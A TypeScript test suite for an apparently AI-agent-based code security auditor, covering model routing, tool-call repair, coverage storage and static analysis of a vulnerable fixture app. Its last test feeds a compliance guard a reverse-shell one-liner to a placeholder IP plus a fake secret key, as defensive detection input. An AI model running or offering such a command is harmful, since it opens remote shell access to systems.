import { afterEach, describe, expect, test } from 'bun:test';
import { existsSync, mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import {
  ModelRouter,
  OpenAICompatRuntime,
  OutputSpillManager,
  ReasoningReplayState,
  ToolCallIdRewriter,
  VerifierUnavailableError,
  buildAnthropicSystemBlocks,
  clampToolCalls,
  loadConfig,
  loadConfigFromYamlString,
  repairToolArguments,
} from '../packages/router/src';
import { PolicyZoneViolationError, validatePolicyZoneIsolation } from '../packages/schema/src';
import { RunStore } from '../packages/store/src';
import { runStaticBaseline } from '../packages/static-engine/src';
import { runNativeComplianceGuard, runNativeFactGuard } from '../packages/native/src';
import { renderAuditUnitInput, renderAuditorSystemPrompt } from '../packages/prompts/src';

const REPO_ROOT = resolve(import.meta.dir, '..');
const EXAMPLE_CONFIG = resolve(REPO_ROOT, 'config.example.yml');
const VULN_SHOP = resolve(REPO_ROOT, 'tests/fixtures/vuln-shop');

const tempDirs: string[] = [];
function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    rmSync(dir, { recursive: true, force: true });
  }
});

describe('Schema & PolicyZone isolation', () => {
  test('config.example.yml parses and passes strict PolicyZone isolation', () => {
    const { config } = loadConfig(EXAMPLE_CONFIG);
    expect(config.policyZones.strictZoneIsolation).toBe(true);
    expect(() => validatePolicyZoneIsolation(config)).not.toThrow();
    expect(config.modelRoles.poc_verifier?.primary).toBe('local_deepseek/deepseek-flash-1214');
  });

  test('rejects cross-zone fallback violation', () => {
    const raw = readFileSync(EXAMPLE_CONFIG, 'utf8').replace(
      '      - local_deepseek_backup/deepseek-flash-1214',
      '      - anthropic_api/claude-sonnet-4.5',
    );
    expect(() => loadConfigFromYamlString(raw)).toThrow(PolicyZoneViolationError);
  });

  test('rejects missing required role', () => {
    const { config } = loadConfig(EXAMPLE_CONFIG);
    const cloned = structuredClone(config);
    delete cloned.modelRoles.smol;
    expect(() => validatePolicyZoneIsolation(cloned)).toThrow(PolicyZoneViolationError);
  });
});

describe('TurnGuard middlewares', () => {
  test('ReasoningReplayState records and consumes reasoning content', () => {
    const replay = new ReasoningReplayState(true);
    replay.record('step 1. ');
    replay.record('step 2.');
    expect(replay.consumeForAssistantMessage()).toBe('step 1. step 2.');
    expect(replay.consumeForAssistantMessage()).toBeUndefined();
  });

  test('ToolCallIdRewriter prefixes ids per turn to avoid collisions', () => {
    const rewriter = new ToolCallIdRewriter(true);
    rewriter.nextTurn();
    const id1 = rewriter.rewriteIncomingId('call_0', 0);
    rewriter.nextTurn();
    const id2 = rewriter.rewriteIncomingId('call_0', 0);
    expect(id1).not.toBe(id2);
    expect(id1).toBe('t01_call_0');
    expect(id2).toBe('t02_call_0');
    expect(rewriter.resolveForUpstream(id2)).toBe('call_0');
  });

  test('repairToolArguments fixes fenced, trailing-comma, and unclosed JSON', () => {
    const res = repairToolArguments('```json\n{"path": "a.ts", "line": 10,\n```');
    expect(res.ok).toBe(true);
    expect(res.wasRepaired).toBe(true);
    expect(res.parsed).toEqual({ path: 'a.ts', line: 10 });

    const bad = repairToolArguments('not json at all');
    expect(bad.ok).toBe(false);
    expect(bad.error).toContain('Malformed tool arguments');
  });

  test('clampToolCalls caps runaway responses', () => {
    const calls = Array.from({ length: 5 }, (_, i) => ({
      id: `c${i}`,
      name: 'read_file',
      argumentsRaw: '{}',
    }));
    const { kept, droppedCount } = clampToolCalls(calls, 2);
    expect(kept.length).toBe(2);
    expect(droppedCount).toBe(3);
  });

  test('OutputSpillManager writes oversized output atomically to spill dir', () => {
    const dir = makeTempDir('shrike-spill-');
    const mgr = new OutputSpillManager({ spillDir: dir, maxLines: 20, maxBytes: 1024 });
    const huge = Array.from({ length: 120 }, (_, i) => `line ${i + 1}`).join('\n');
    const res = mgr.bound(huge, 'sandbox_exec');
    expect(res.spilled).toBe(true);
    expect(res.spillPath).toBeDefined();
    expect(existsSync(res.spillPath!)).toBe(true);
    expect(res.content).toContain('OUTPUT SPILLED');
    expect(res.content).toContain('line 1');
    expect(res.content).toContain('line 120');
  });
});

describe('ModelRouter & OpenAICompatRuntime', () => {
  test('Anthropic cache_point splits into ephemeral cached prefix + dynamic suffix', () => {
    const blocks = buildAnthropicSystemBlocks('STATIC RULES\n<cache_point>\nDYNAMIC UNIT', true);
    expect(blocks.length).toBe(2);
    expect(blocks[0]?.cache_control).toEqual({ type: 'ephemeral' });
    expect(blocks[1]?.cache_control).toBeUndefined();
  });

  test('poc_verifier throws VerifierUnavailableError when all same-zone providers fail', async () => {
    const { config } = loadConfig(EXAMPLE_CONFIG);
    config.retry.maxAttemptsPerModel = 1;
    config.retry.backoffBaseMs = 0;

    const router = new ModelRouter(config, {
      openai_compat: {
        kind: 'openai_compat',
        async healthCheck() {
          return { ok: false, latencyMs: 1, detail: 'down' };
        },
        async spawnSession() {
          throw new Error('connection refused');
        },
      },
    });

    await expect(
      router.spawnForRole('poc_verifier', {
        runId: 'r1',
        agentId: 'v1',
        systemPrompt: 'verify',
        allowedTools: [],
        workspacePath: REPO_ROOT,
        workspaceMode: 'readonly',
      }),
    ).rejects.toThrow(VerifierUnavailableError);
  });

  test('OpenAICompatRuntime parses SSE stream and falls back to non-streaming on failure', async () => {
    let seenStreamFlags: boolean[] = [];
    const server = Bun.serve({
      port: 0,
      async fetch(req) {
        const url = new URL(req.url);
        if (url.pathname === '/v1/models') {
          return Response.json({ data: [{ id: 'deepseek-flash-1214' }] });
        }
        if (url.pathname === '/v1/chat/completions') {
          const body = (await req.json()) as { stream?: boolean };
          seenStreamFlags.push(Boolean(body.stream));
          if (body.stream) {
            return new Response('boom', { status: 500 });
          }
          return Response.json({
            choices: [
              {
                finish_reason: 'tool_calls',
                message: {
                  reasoning_content: 'checking concurrency',
                  content: 'calling tool',
                  tool_calls: [
                    {
                      id: 'call_0',
                      function: { name: 'proxy_list_requests', arguments: '{"limit": 5,}' },
                    },
                  ],
                },
              },
            ],
            usage: { prompt_tokens: 10, completion_tokens: 20 },
          });
        }
        return new Response('not found', { status: 404 });
      },
    });

    try {
      const rt = new OpenAICompatRuntime({
        local: {
          runtime: 'openai_compat',
          baseUrl: `http://127.0.0.1:${server.port}/v1`,
          policyZone: 'sandbox_verifier',
          billing: 'self_hosted',
          capabilities: {
            replayReasoningContent: true,
            rewriteToolCallIds: true,
            repairMalformedToolJson: true,
            disableStreamingFallback: true,
          },
        },
      });
      const hc = await rt.healthCheck('local');
      expect(hc.ok).toBe(true);

      const session = await rt.spawnSession({
        providerId: 'local',
        runId: 'r1',
        agentId: 'a1',
        role: 'poc_verifier',
        policyZone: 'sandbox_verifier',
        effort: 'medium',
        modelId: 'deepseek-flash-1214',
        systemPrompt: 'sys',
        allowedTools: [],
        workspacePath: REPO_ROOT,
        workspaceMode: 'readonly',
      });

      const events = [];
      for await (const ev of session.send({ role: 'user', content: 'hi' })) {
        events.push(ev);
      }
      expect(seenStreamFlags).toEqual([true, false]);
      const warning = events.find((e) => e.type === 'warning');
      expect(warning).toBeDefined();
      const tc = events.find((e) => e.type === 'tool_call');
      expect(tc).toBeDefined();
      if (tc && tc.type === 'tool_call') {
        expect(tc.payload.id).toBe('t01_call_0');
        expect(tc.payload.parsedArguments).toEqual({ limit: 5 });
      }
    } finally {
      server.stop(true);
    }
  });
});

describe('RunStore (SQLite + coverage dedupe)', () => {
  test('enforces unique (surface, riskArea) and keeps history on update', () => {
    const dir = makeTempDir('shrike-store-');
    const store = new RunStore(dir, 'run-001');
    const first = store.recordCoverage({
      surface: 'POST /api/orders/:id/pay',
      riskArea: 'race_condition',
      outcome: 'needs_follow_up',
      evidence: 'waiting for DB isolation check',
      agentName: 'auditor-1',
    });
    expect(first.success).toBe(true);

    const dup = store.recordCoverage({
      surface: 'post /api/orders/:id/pay',
      riskArea: 'race_condition',
      outcome: 'ruled_out',
      evidence: 'lock found',
    });
    expect(dup.success).toBe(false);
    expect(dup.existingEntryId).toBe(first.entry?.entryId);

    const upd = store.updateCoverage({
      entryId: first.entry!.entryId,
      outcome: 'ruled_out',
      evidence: 'Confirmed SELECT ... FOR UPDATE at dao/order.ts:12',
      agentName: 'verifier-1',
    });
    expect(upd.success).toBe(true);
    expect(upd.entry?.history.length).toBe(1);
    expect(upd.entry?.history[0]?.outcome).toBe('needs_follow_up');
    expect(existsSync(join(store.runDir, 'coverage.json'))).toBe(true);
    store.close();
  });
});

describe('Rust native integration & Prompts', () => {
  test('static-engine slices vuln-shop fixture with cross-file chain and siblings', async () => {
    const res = await runStaticBaseline({ targetPath: VULN_SHOP });
    expect(res.units.length).toBeGreaterThanOrEqual(1);
    const unit = res.units[0]!;
    expect(unit.entry.symbol).toBe('POST /api/orders/:id/pay');
    expect(unit.middlewares.some((m) => m.symbol === 'jwtAuth')).toBe(true);
    expect(unit.callees.some((c) => c.symbol === 'redeemCoupon')).toBe(true);
    expect(unit.sinks.some((s) => s.file === 'dao/order.ts')).toBe(true);
    expect(unit.siblings.some((s) => s.file === 'services/refund.ts')).toBe(true);

    const sysPrompt = renderAuditorSystemPrompt({});
    expect(sysPrompt).toContain('<cache_point>');
    const userPrompt = renderAuditUnitInput(
      {
        moduleOverview: 'order payment',
        rolesAndPermissions: [],
        trustBoundaries: [],
        knownProtections: [],
      },
      unit,
    );
    expect(userPrompt).toContain('services/refund.ts');
  });

  test('shrike-guard verifies valid locations and catches compliance violations', async () => {
    const fact = await runNativeFactGuard(VULN_SHOP, [
      {
        file: 'services/coupon.ts',
        startLine: 4,
        endLine: 6,
        symbol: 'redeemCoupon',
        role: 'control',
        snippet: 'export async function redeemCoupon(db: any, couponId: string) {',
      },
    ]);
    expect(fact.ok).toBe(true);

    const comp = await runNativeComplianceGuard({
      note: 'Do not include bash -i >& /dev/tcp/1.2.3.4/9000 or sk-secretkey1234567890',
    });
    expect(comp.ok).toBe(false);
    expect(comp.secretsFound.length).toBeGreaterThanOrEqual(1);
  });
});
